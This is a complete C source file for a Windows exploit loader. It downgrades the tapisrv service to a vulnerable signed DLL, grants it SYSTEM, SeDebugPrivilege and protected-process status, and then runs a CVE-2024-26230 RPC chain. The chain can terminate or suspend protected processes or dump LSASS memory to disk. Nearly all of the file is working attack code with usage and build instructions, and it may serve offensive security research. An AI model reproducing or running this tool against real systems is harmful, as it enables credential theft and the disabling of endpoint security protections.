/*
 * pplhost_loader.c
 *
 * Admin -> PPL via tapisrv downgrade + CVE-2024-26230.
 *
 *   0. Extract the embedded MS-signed catalog and install it into the
 *      system catalog database (CryptCATAdminAddCatalog).
 *   1. Stop all dependent services, then stop tapisrv itself.
 *   2. Switch the service account to LocalSystem.
 *   3. Extract the embedded vulnerable tapisrv.dll to C:\ppltest\tapisrv.dll.
 *   4. Point Parameters\ServiceDll at the extracted DLL.
 *   5. Add SeDebugPrivilege to the service's RequiredPrivileges.
 *   6. Raise the service to PPL (SERVICE_LAUNCH_PROTECTED_WINDOWS_LIGHT).
 *   7. Start tapisrv (now PPL / SYSTEM / SeDebug / vulnerable).
 *   8. Run the CVE-2024-26230 RPC chain in-process (worker thread) over
 *      ncalrpc:tapsrvlpc and execute the selected payload
 *      (terminate / suspend / dump) inside the PPL host.
 *
 * Runtime usage:
 *   pplhost.exe [--rerun] terminate  <target_process>
 *   pplhost.exe [--rerun] suspend    <target_process>
 *   pplhost.exe [--rerun] dump_lsass
 *   --rerun     : skip phases 0-6 (catalog/dll/SCM setup); just (re)start
 *                 the already-downgraded service and run the RPC chain.
 *                 Use after a first full run when you want a different
 *                 action/target without redoing the staging.
 *
 * Build: use ..\build.bat. Manual:
 *   rc /nologo pplhost_loader.rc
 *   cl /nologo /W4 /O2 pplhost_loader.c pplhost_loader.res \
 *      /link advapi32.lib wintrust.lib crypt32.lib
 */

#define WIN32_LEAN_AND_MEAN
#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <wincrypt.h>
#pragma warning(push)
#pragma warning(disable: 4201) /* nameless struct/union in SDK headers */
#include <winsvc.h>
#include <mscat.h>
#pragma warning(pop)
#include <stdio.h>

#include "../CVE-2024-26230/exp/exp.h"

/* Resource IDs – must match pplhost_loader.rc */
#define IDR_CATALOG  101
#define IDR_DLL      102

/* -------------------------------------------------------------------------
 * Hard-coded configuration
 * ---------------------------------------------------------------------- */
#define TARGET_SERVICE      L"tapisrv"
#define TARGET_ACCOUNT      L"LocalSystem"
#define TARGET_PASSWORD     L""

#define REG_SVC_PATH        L"SYSTEM\\CurrentControlSet\\Services\\tapisrv"
#define TARGET_PRIVILEGE    L"SeDebugPrivilege"
#define TARGET_DLL_DIR      L"c:\\ppltest"
#define TARGET_DLL          L"c:\\ppltest\\tapisrv.dll"
#define REG_PARAM_PATH      L"SYSTEM\\CurrentControlSet\\Services\\tapisrv\\Parameters"
#define REG_DLL_VALUE       L"ServiceDll"

/* Where the dump payload writes its output (svchost CWD is System32). */
#define DUMP_PATH           L"c:\\windows\\system32\\lsass.dmp"

/* SERVICE_CONFIG_LAUNCH_PROTECTED / SERVICE_LAUNCH_PROTECTED_WINDOWS_LIGHT
 * are defined in winsvc.h (SDK 10.0.26100+). Guard in case of older SDKs. */
#ifndef SERVICE_CONFIG_REQUIRED_PRIVILEGES_INFO
#define SERVICE_CONFIG_REQUIRED_PRIVILEGES_INFO  6
#endif

#ifndef SERVICE_CONFIG_LAUNCH_PROTECTED
#define SERVICE_CONFIG_LAUNCH_PROTECTED  12
#endif

#ifndef SERVICE_LAUNCH_PROTECTED_WINDOWS_LIGHT
#define SERVICE_LAUNCH_PROTECTED_WINDOWS_LIGHT  2
#endif

/* -------------------------------------------------------------------------
 * Helpers
 * ---------------------------------------------------------------------- */
static void print_win32_error(const char *context, DWORD err)
{
    char buf[512] = {0};
    FormatMessageA(
        FORMAT_MESSAGE_FROM_SYSTEM | FORMAT_MESSAGE_IGNORE_INSERTS,
        NULL, err, 0, buf, sizeof(buf) - 1, NULL);

    size_t len = strlen(buf);
    while (len > 0 && (buf[len-1] == '\r' || buf[len-1] == '\n'))
        buf[--len] = '\0';
    printf("[-] %s (error %lu): %s\n", context, (unsigned long)err, buf);
}

static BOOL wait_for_state(SC_HANDLE hSvc, DWORD desired, DWORD timeout_ms)
{
    SERVICE_STATUS ss = {0};
    DWORD elapsed = 0;
    while (elapsed < timeout_ms) {
        if (!QueryServiceStatus(hSvc, &ss)) return FALSE;
        if (ss.dwCurrentState == desired) return TRUE;
        Sleep(500);
        elapsed += 500;
    }
    return FALSE;
}

static BOOL stop_service_handle(SC_HANDLE hSvc, const wchar_t *name)
{
    SERVICE_STATUS ss = {0};
    if (!QueryServiceStatus(hSvc, &ss)) return FALSE;
    if (ss.dwCurrentState == SERVICE_STOPPED) {
        printf("[*] '%ls' is already stopped.\n", name);
        return TRUE;
    }
    printf("[*] Stopping '%ls'...\n", name);
    if (!ControlService(hSvc, SERVICE_CONTROL_STOP, &ss)) {
        DWORD err = GetLastError();
        if (err == ERROR_SERVICE_NOT_ACTIVE) {
            printf("[*] '%ls' was not active.\n", name);
            return TRUE;
        }
        print_win32_error("ControlService(STOP)", err);
        if (err == ERROR_ACCESS_DENIED) {
            printf("[!] Continuing anyway (service may be PPL-protected).\n");
            return TRUE;
        }
        return FALSE;
    }
    if (!wait_for_state(hSvc, SERVICE_STOPPED, 30000)) {
        printf("[-] Timed out waiting for '%ls' to stop.\n", name);
        return FALSE;
    }
    printf("[+] '%ls' stopped.\n", name);
    return TRUE;
}

static BOOL extract_resource_to_file(WORD res_id, const wchar_t *dest,
                                     const char *label)
{
    HRSRC hRes = FindResourceW(NULL, MAKEINTRESOURCEW(res_id),
                               MAKEINTRESOURCEW(10) /* RT_RCDATA */);
    if (!hRes) {
        print_win32_error("FindResourceW", GetLastError());
        printf("    (resource: %s)\n", label);
        return FALSE;
    }
    HGLOBAL hGlob = LoadResource(NULL, hRes);
    if (!hGlob) {
        print_win32_error("LoadResource", GetLastError());
        return FALSE;
    }
    const void *data = LockResource(hGlob);
    DWORD size = SizeofResource(NULL, hRes);
    if (!data || size == 0) {
        printf("[-] Resource '%s' is empty or could not be locked.\n", label);
        return FALSE;
    }

    HANDLE hFile = CreateFileW(dest, GENERIC_WRITE, 0, NULL,
                               CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        print_win32_error("CreateFileW", GetLastError());
        printf("    (path: %ls)\n", dest);
        return FALSE;
    }

    DWORD written = 0;
    BOOL ok = WriteFile(hFile, data, size, &written, NULL);
    CloseHandle(hFile);
    if (!ok || written != size) {
        print_win32_error("WriteFile", GetLastError());
        DeleteFileW(dest);
        return FALSE;
    }

    printf("[+] Extracted %s to '%ls' (%lu bytes).\n",
           label, dest, (unsigned long)size);
    return TRUE;
}

/* -------------------------------------------------------------------------
 * Phase 0 – Extract embedded catalog and install it into the system store
 * ---------------------------------------------------------------------- */

/*
 * Extract the catalog resource to %TEMP%\Signature.cat.
 * On success *out_path receives the NUL-terminated path (caller must
 * call DeleteFileW + HeapFree when done).
 */
static BOOL extract_catalog_resource(wchar_t **out_path)
{
    wchar_t tmp_dir[MAX_PATH];
    if (!GetTempPathW(MAX_PATH, tmp_dir)) {
        print_win32_error("GetTempPathW", GetLastError());
        return FALSE;
    }

    size_t alloc = (wcslen(tmp_dir) + 32) * sizeof(wchar_t);
    wchar_t *path = (wchar_t *)HeapAlloc(GetProcessHeap(), 0, alloc);
    if (!path) {
        printf("[-] HeapAlloc failed for catalog path.\n");
        return FALSE;
    }
    _snwprintf(path, alloc / sizeof(wchar_t), L"%sSignature.cat", tmp_dir);

    if (!extract_resource_to_file(IDR_CATALOG, path, "catalog")) {
        HeapFree(GetProcessHeap(), 0, path);
        return FALSE;
    }

    *out_path = path;
    return TRUE;
}

/*
 * Install a catalog file into the system catalog database.
 * This is the API equivalent of "signtool catdb /u <file>":
 *   - CryptCATAdminAcquireContext  (open the catalog admin context)
 *   - CryptCATAdminAddCatalog      (add / replace the catalog)
 *   - CryptCATAdminReleaseCatalogContext / CryptCATAdminReleaseContext
 */
static BOOL phase_install_catalog(const wchar_t *cat_path)
{
    printf("[*] Installing catalog into system store...\n");

    HCATADMIN hCatAdmin = NULL;
    /* {F750E6C3-38EE-11D1-85E5-00C04FC295EE} is the driver-signing
       subsystem – same one signtool catdb /u targets.  Catalogs land
       in CatRoot\{F750E6C3-...} where WinVerifyTrust looks them up. */
    static const GUID DRIVER_ACTION_VERIFY = {
        0xF750E6C3, 0x38EE, 0x11D1,
        {0x85, 0xE5, 0x00, 0xC0, 0x4F, 0xC2, 0x95, 0xEE}
    };
    if (!CryptCATAdminAcquireContext(&hCatAdmin, &DRIVER_ACTION_VERIFY, 0)) {
        print_win32_error("CryptCATAdminAcquireContext", GetLastError());
        return FALSE;
    }

    HCATINFO hCatInfo = CryptCATAdminAddCatalog(
        hCatAdmin,
        (PWSTR)cat_path,   /* path to the .cat file */
        NULL,              /* selective catalog name (NULL = use original) */
        0                  /* flags */
    );
    if (!hCatInfo) {
        print_win32_error("CryptCATAdminAddCatalog", GetLastError());
        CryptCATAdminReleaseContext(hCatAdmin, 0);
        return FALSE;
    }

    printf("[+] Catalog installed successfully.\n");

    CryptCATAdminReleaseCatalogContext(hCatAdmin, hCatInfo, 0);
    CryptCATAdminReleaseContext(hCatAdmin, 0);
    return TRUE;
}

/* -------------------------------------------------------------------------
 * Phase 1 – Stop dependents, then the target service
 * ---------------------------------------------------------------------- */
static BOOL phase_stop(SC_HANDLE hScm, SC_HANDLE hTarget)
{
    DWORD bytes_needed = 0, count = 0;

    EnumDependentServicesW(hTarget, SERVICE_ACTIVE, NULL, 0, &bytes_needed, &count);
    if (GetLastError() != ERROR_MORE_DATA && bytes_needed == 0) {
        printf("[*] No active dependent services found.\n");
        goto stop_target;
    }

    LPENUM_SERVICE_STATUSW deps =
        (LPENUM_SERVICE_STATUSW)HeapAlloc(GetProcessHeap(), 0, bytes_needed);
    if (!deps) {
        printf("[-] HeapAlloc failed for dependent service list.\n");
        return FALSE;
    }

    if (!EnumDependentServicesW(hTarget, SERVICE_ACTIVE, deps,
                                bytes_needed, &bytes_needed, &count)) {
        print_win32_error("EnumDependentServicesW", GetLastError());
        HeapFree(GetProcessHeap(), 0, deps);
        return FALSE;
    }

    printf("[*] Found %lu active dependent service(s). Stopping them first...\n",
           (unsigned long)count);

    for (DWORD i = 0; i < count; i++) {
        SC_HANDLE hDep = OpenServiceW(hScm, deps[i].lpServiceName,
                                      SERVICE_STOP | SERVICE_QUERY_STATUS);
        if (!hDep) {
            print_win32_error("OpenServiceW (dependent)", GetLastError());
            HeapFree(GetProcessHeap(), 0, deps);
            return FALSE;
        }
        BOOL ok = stop_service_handle(hDep, deps[i].lpServiceName);
        CloseServiceHandle(hDep);
        if (!ok) {
            HeapFree(GetProcessHeap(), 0, deps);
            return FALSE;
        }
    }
    HeapFree(GetProcessHeap(), 0, deps);

stop_target:
    return stop_service_handle(hTarget, TARGET_SERVICE);
}

/* -------------------------------------------------------------------------
 * Phase 2 – Update account via ChangeServiceConfigW
 * ---------------------------------------------------------------------- */
static BOOL phase_update_account(SC_HANDLE hSvc)
{
    printf("[*] Updating logon account to '%ls'...\n", TARGET_ACCOUNT);
    BOOL ok = ChangeServiceConfigW(
        hSvc,
        SERVICE_NO_CHANGE,   /* dwServiceType */
        SERVICE_NO_CHANGE,   /* dwStartType */
        SERVICE_NO_CHANGE,   /* dwErrorControl */
        NULL,                /* lpBinaryPathName */
        NULL,                /* lpLoadOrderGroup */
        NULL,                /* lpdwTagId */
        NULL,                /* lpDependencies */
        TARGET_ACCOUNT,      /* lpServiceStartName */
        TARGET_PASSWORD,     /* lpPassword */
        NULL                 /* lpDisplayName */
    );
    if (!ok) {
        DWORD err = GetLastError();
        print_win32_error("ChangeServiceConfigW (account)", err);
        printf("[!] Continuing anyway (service may already be PPL-protected).\n");
    } else {
        printf("[+] Account updated to '%ls'.\n", TARGET_ACCOUNT);
    }
    return TRUE;
}

/* -------------------------------------------------------------------------
 * Phase 3 – Extract the service DLL to the target path
 * ---------------------------------------------------------------------- */
static BOOL phase_extract_dll(void)
{
    printf("[*] Ensuring target directory '%ls' exists...\n", TARGET_DLL_DIR);
    if (!CreateDirectoryW(TARGET_DLL_DIR, NULL)) {
        DWORD err = GetLastError();
        if (err != ERROR_ALREADY_EXISTS) {
            print_win32_error("CreateDirectoryW", err);
            return FALSE;
        }
    }

    printf("[*] Extracting service DLL to '%ls'...\n", TARGET_DLL);
    if (!extract_resource_to_file(IDR_DLL, TARGET_DLL, "DLL"))
        return FALSE;

    printf("[+] Service DLL deployed.\n");
    return TRUE;
}

/* -------------------------------------------------------------------------
 * Phase 4 – Update ServiceDll in the registry (point at extracted DLL)
 * ---------------------------------------------------------------------- */
static BOOL write_service_dll_at(HKEY hKey, const char *label)
{
    LONG rc = RegSetValueExW(hKey, REG_DLL_VALUE, 0, REG_EXPAND_SZ,
                             (const BYTE *)TARGET_DLL,
                             (DWORD)((wcslen(TARGET_DLL) + 1) * sizeof(wchar_t)));
    if (rc != ERROR_SUCCESS) {
        print_win32_error("RegSetValueExW (ServiceDll)", (DWORD)rc);
        return FALSE;
    }
    printf("[+] ServiceDll set under %s.\n", label);
    return TRUE;
}

static BOOL phase_update_dll(void)
{
    printf("[*] Writing ServiceDll registry value to '%ls'...\n", TARGET_DLL);

    HKEY hKey = NULL;
    LONG rc = RegOpenKeyExW(HKEY_LOCAL_MACHINE, REG_PARAM_PATH,
                            0, KEY_SET_VALUE, &hKey);
    if (rc == ERROR_SUCCESS) {
        BOOL ok = write_service_dll_at(hKey, "Parameters");
        RegCloseKey(hKey);
        return ok;
    }

    if (rc == ERROR_FILE_NOT_FOUND) {
        printf("[.] Parameters key absent -- falling back to service root.\n");
        rc = RegOpenKeyExW(HKEY_LOCAL_MACHINE, REG_SVC_PATH,
                           0, KEY_SET_VALUE, &hKey);
        if (rc != ERROR_SUCCESS) {
            print_win32_error("RegOpenKeyExW (service root)", (DWORD)rc);
            return FALSE;
        }
        BOOL ok = write_service_dll_at(hKey, "service root");
        RegCloseKey(hKey);
        return ok;
    }

    print_win32_error("RegOpenKeyExW (Parameters)", (DWORD)rc);
    return FALSE;
}

/* -------------------------------------------------------------------------
 * Phase 5 – Add SeDebugPrivilege to RequiredPrivileges
 *
 * Reads the existing REG_MULTI_SZ, appends the privilege if absent,
 * then pushes it via ChangeServiceConfig2W.
 * ---------------------------------------------------------------------- */
static BOOL phase_add_privilege(SC_HANDLE hSvc)
{
    printf("[*] Checking RequiredPrivileges for '%ls'...\n", TARGET_PRIVILEGE);

    /* Read existing RequiredPrivileges from the registry */
    HKEY hKey = NULL;
    LONG rc = RegOpenKeyExW(HKEY_LOCAL_MACHINE, REG_SVC_PATH,
                            0, KEY_READ, &hKey);
    wchar_t buf[4096];
    DWORD buf_bytes = sizeof(buf);
    DWORD reg_type = 0;
    DWORD existing_len = 0;
    BOOL found = FALSE;

    if (rc == ERROR_SUCCESS) {
        rc = RegQueryValueExW(hKey, L"RequiredPrivileges", NULL,
                              &reg_type, (BYTE *)buf, &buf_bytes);
        RegCloseKey(hKey);

        if (rc == ERROR_SUCCESS && reg_type == REG_MULTI_SZ) {
            const wchar_t *p = buf;
            while (*p) {
                if (_wcsicmp(p, TARGET_PRIVILEGE) == 0)
                    found = TRUE;
                p += wcslen(p) + 1;
            }
            existing_len = (DWORD)(p - buf);
        }
    } else {
        RegCloseKey(hKey);
    }

    if (found) {
        printf("[*] '%ls' already present -- skipping.\n", TARGET_PRIVILEGE);
        return TRUE;
    }

    /* Append: copy privilege string after existing entries, then double-NUL */
    size_t priv_len = wcslen(TARGET_PRIVILEGE);
    if ((existing_len + priv_len + 2) * sizeof(wchar_t) > sizeof(buf)) {
        printf("[-] RequiredPrivileges buffer too small.\n");
        return FALSE;
    }
    memcpy(&buf[existing_len], TARGET_PRIVILEGE,
           (priv_len + 1) * sizeof(wchar_t));
    buf[existing_len + priv_len + 1] = L'\0';  /* double-NUL terminator */

    /* Push via SCM API (SERVICE_REQUIRED_PRIVILEGES_INFOW is just a LPCWSTR) */
    SERVICE_REQUIRED_PRIVILEGES_INFOW priv_info;
    priv_info.pmszRequiredPrivileges = buf;

    BOOL ok = ChangeServiceConfig2W(hSvc,
                                    SERVICE_CONFIG_REQUIRED_PRIVILEGES_INFO,
                                    &priv_info);
    if (!ok) {
        DWORD err = GetLastError();
        print_win32_error("ChangeServiceConfig2W (privileges)", err);
        printf("[!] Continuing anyway (service may already be PPL-protected).\n");
    } else {
        printf("[+] '%ls' added to RequiredPrivileges.\n", TARGET_PRIVILEGE);
    }
    return TRUE;
}

/* -------------------------------------------------------------------------
 * Phase 6 – Harden to PPL (Windows Light)
 * ---------------------------------------------------------------------- */
static BOOL phase_set_ppl(SC_HANDLE hSvc)
{
    printf("[*] Applying PPL (SERVICE_LAUNCH_PROTECTED_WINDOWS_LIGHT)...\n");
    SERVICE_LAUNCH_PROTECTED_INFO info;
    info.dwLaunchProtected = SERVICE_LAUNCH_PROTECTED_WINDOWS_LIGHT;
    BOOL ok = ChangeServiceConfig2W(hSvc, SERVICE_CONFIG_LAUNCH_PROTECTED, &info);
    if (!ok) {
        DWORD err = GetLastError();
        print_win32_error("ChangeServiceConfig2W (PPL)", err);
        printf("[!] Continuing anyway (service may already be PPL-protected).\n");
    } else {
        printf("[+] PPL hardening applied.\n");
    }
    return TRUE;
}

/* -------------------------------------------------------------------------
 * Phase 7 – Start the target service
 * ---------------------------------------------------------------------- */
static BOOL phase_start(SC_HANDLE hSvc)
{
    printf("[*] Starting '%ls'...\n", TARGET_SERVICE);
    if (!StartServiceW(hSvc, 0, NULL)) {
        DWORD err = GetLastError();
        if (err == ERROR_SERVICE_ALREADY_RUNNING) {
            printf("[*] '%ls' is already running.\n", TARGET_SERVICE);
            return TRUE;
        }
        print_win32_error("StartServiceW", err);
        if (err == ERROR_ACCESS_DENIED) {
            printf("[!] Continuing anyway (service may be PPL-protected).\n");
            return TRUE;
        }
        return FALSE;
    }
    if (!wait_for_state(hSvc, SERVICE_RUNNING, 30000)) {
        printf("[-] Timed out waiting for '%ls' to reach SERVICE_RUNNING.\n",
               TARGET_SERVICE);
        return FALSE;
    }
    printf("[+] '%ls' is running.\n", TARGET_SERVICE);
    return TRUE;
}

/* -------------------------------------------------------------------------
 * Phase 8 – Run the RPC client in-process on a worker thread.
 *
 * If the heap groom wedges (blocking ClientRequest), stop tapisrv to tear
 * down the ALPC endpoint; the worker's RPC call then faults out and the
 * thread returns.
 * ---------------------------------------------------------------------- */
#define EXP_TIMEOUT_MS  120000

static BOOL phase_run_exploit(SC_HANDLE hScm, SC_HANDLE hSvc)
{
    printf("[*] Starting RPC client thread...\n");

    HANDLE hThread = CreateThread(NULL, 0, run_exploit_thread, NULL, 0, NULL);
    if (!hThread) {
        print_win32_error("CreateThread", GetLastError());
        return FALSE;
    }

    DWORD wait = WaitForSingleObject(hThread, EXP_TIMEOUT_MS);
    if (wait == WAIT_TIMEOUT) {
        printf("[!] RPC client timed out; stopping '%ls' to unwedge.\n",
               TARGET_SERVICE);
        phase_stop(hScm, hSvc);
        WaitForSingleObject(hThread, INFINITE);
    }

    DWORD rc = 1;
    GetExitCodeThread(hThread, &rc);
    CloseHandle(hThread);

    if (rc != 0) {
        printf("[-] RPC client returned %lu.\n", (unsigned long)rc);
        return FALSE;
    }
    printf("[+] RPC client completed.\n");
    return TRUE;
}

#define DUMP_POLL_MS        500
#define DUMP_STABLE_POLLS   4
#define DUMP_TIMEOUT_MS     45000

static BOOL wait_for_dump(void)
{
    printf("[*] Polling '%ls' (<= %lu s)...\n",
           DUMP_PATH, (unsigned long)(DUMP_TIMEOUT_MS / 1000));

    ULONGLONG last_size = (ULONGLONG)-1;
    DWORD stable = 0;
    DWORD elapsed = 0;

    while (elapsed < DUMP_TIMEOUT_MS) {
        WIN32_FILE_ATTRIBUTE_DATA fad;
        if (GetFileAttributesExW(DUMP_PATH, GetFileExInfoStandard, &fad)) {
            ULARGE_INTEGER sz;
            sz.HighPart = fad.nFileSizeHigh;
            sz.LowPart  = fad.nFileSizeLow;
            if (sz.QuadPart == last_size) {
                if (++stable >= DUMP_STABLE_POLLS) {
                    printf("[+] DUMP: %ls  (%llu bytes)\n",
                           DUMP_PATH, (unsigned long long)sz.QuadPart);
                    return TRUE;
                }
            } else {
                stable = 0;
                last_size = sz.QuadPart;
            }
        }
        Sleep(DUMP_POLL_MS);
        elapsed += DUMP_POLL_MS;
    }

    printf("[-] No dump appeared at '%ls' within timeout.\n", DUMP_PATH);
    return FALSE;
}

/* -------------------------------------------------------------------------
 * Entry point
 * ---------------------------------------------------------------------- */
static BOOL narrow(const wchar_t *w, char *out, size_t cap)
{
    return WideCharToMultiByte(CP_ACP, 0, w, -1, out, (int)cap, NULL, NULL) > 0;
}

int wmain(int argc, wchar_t **argv)
{
    int ai = 1;
    BOOL rerun = FALSE;
    if (argc > ai && (_wcsicmp(argv[ai], L"--rerun") == 0 ||
                      _wcsicmp(argv[ai], L"--exploit-only") == 0)) {
        rerun = TRUE;
        ai++;
    }
    if (argc <= ai) {
        printf("usage: %ls [--rerun] terminate  <target_process>\n"
               "       %ls [--rerun] suspend    <target_process>\n"
               "       %ls [--rerun] dump_lsass\n"
               "  <target_process>: case-sensitive\n",
               argv[0], argv[0], argv[0]);
        return 2;
    }

    char action[32] = {0};
    char target[64] = {0};
    if (!narrow(argv[ai], action, sizeof(action))) return 2;
    const char *target_p = NULL;
    if (argc > ai + 1) {
        if (!narrow(argv[ai + 1], target, sizeof(target))) return 2;
        target_p = target;
    }

    int prep_rc = prepare_exploit(action, target_p);
    if (prep_rc) return prep_rc;

    BOOL is_dump = (_stricmp(action, "dump_lsass") == 0);

    BOOL elevated = FALSE;
    HANDLE hToken = NULL;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken)) {
        TOKEN_ELEVATION te = {0};
        DWORD ret_len = 0;
        if (GetTokenInformation(hToken, TokenElevation, &te, sizeof(te), &ret_len))
            elevated = te.TokenIsElevated;
        CloseHandle(hToken);
    }
    if (!elevated) {
        printf("[-] This tool must run from an elevated (Administrator) shell.\n");
        return 1;
    }

    if (rerun) printf("[*] mode: rerun (skipping setup)\n");
    printf("[*] Target service : %ls\n", TARGET_SERVICE);

    SC_HANDLE hScm = OpenSCManagerW(NULL, NULL, SC_MANAGER_CONNECT);
    if (!hScm) {
        print_win32_error("OpenSCManagerW", GetLastError());
        return 1;
    }

    /* Open the target service. In rerun mode the service is already PPL,
     * so SCM will refuse SERVICE_CHANGE_CONFIG -- don't ask for it. */
    DWORD svc_access = SERVICE_STOP | SERVICE_START |
                       SERVICE_ENUMERATE_DEPENDENTS | SERVICE_QUERY_STATUS;
    if (!rerun) svc_access |= SERVICE_CHANGE_CONFIG;
    SC_HANDLE hSvc = OpenServiceW(hScm, TARGET_SERVICE, svc_access);
    if (!hSvc) {
        print_win32_error("OpenServiceW (target)", GetLastError());
        CloseServiceHandle(hScm);
        return 1;
    }

    int exit_code = 0;
    wchar_t *cat_path = NULL;

    if (rerun) {
        printf("\n[== Phases 0-6 skipped (--rerun) ==]\n");
    } else {
        /* ---- Phase 0: Install signed catalog ---- */
        printf("\n[== Phase 0: Install Catalog ==]\n");
        if (!extract_catalog_resource(&cat_path))          { exit_code = 1; goto cleanup; }
        if (!phase_install_catalog(cat_path))              { exit_code = 1; goto cleanup_cat; }
        DeleteFileW(cat_path);
        HeapFree(GetProcessHeap(), 0, cat_path);
        cat_path = NULL;

        /* ---- Phase 1: Stop ---- */
        printf("\n[== Phase 1: Stop ==]\n");
        if (!phase_stop(hScm, hSvc)) { exit_code = 1; goto cleanup; }

        /* ---- Phase 2: Update account ---- */
        printf("\n[== Phase 2: Update Account ==]\n");
        if (!phase_update_account(hSvc)) { exit_code = 1; goto cleanup; }

        /* ---- Phase 3: Extract service DLL ---- */
        printf("\n[== Phase 3: Extract Service DLL ==]\n");
        if (!phase_extract_dll()) { exit_code = 1; goto cleanup; }

        /* ---- Phase 4: Update ServiceDll registry ---- */
        printf("\n[== Phase 4: Update ServiceDll ==]\n");
        if (!phase_update_dll()) { exit_code = 1; goto cleanup; }

        /* ---- Phase 5: Add SeDebugPrivilege ---- */
        printf("\n[== Phase 5: Add Privilege ==]\n");
        if (!phase_add_privilege(hSvc)) { exit_code = 1; goto cleanup; }

        /* ---- Phase 6: PPL hardening ---- */
        printf("\n[== Phase 6: PPL Hardening ==]\n");
        if (!phase_set_ppl(hSvc)) { exit_code = 1; goto cleanup; }
    }

    /* ---- Phase 7: Start ---- */
    printf("\n[== Phase 7: Start ==]\n");
    if (!phase_start(hSvc)) { exit_code = 1; goto cleanup; }

    /* ---- Phase 8: RPC client ---- */
    printf("\n[== Phase 8: RPC Client ==]\n");
    if (!phase_run_exploit(hScm, hSvc)) { exit_code = 1; goto cleanup; }

    /* ---- Phase 9: Wait for dump (dump action only) ---- */
    if (is_dump) {
        printf("\n[== Phase 9: Dump ==]\n");
        if (!wait_for_dump()) { exit_code = 1; goto cleanup; }
    }

    printf("\n[+] All phases completed successfully.\n");

cleanup_cat:
    if (cat_path) {
        DeleteFileW(cat_path);
        HeapFree(GetProcessHeap(), 0, cat_path);
    }
cleanup:
    CloseServiceHandle(hSvc);
    CloseServiceHandle(hScm);
    return exit_code;
}
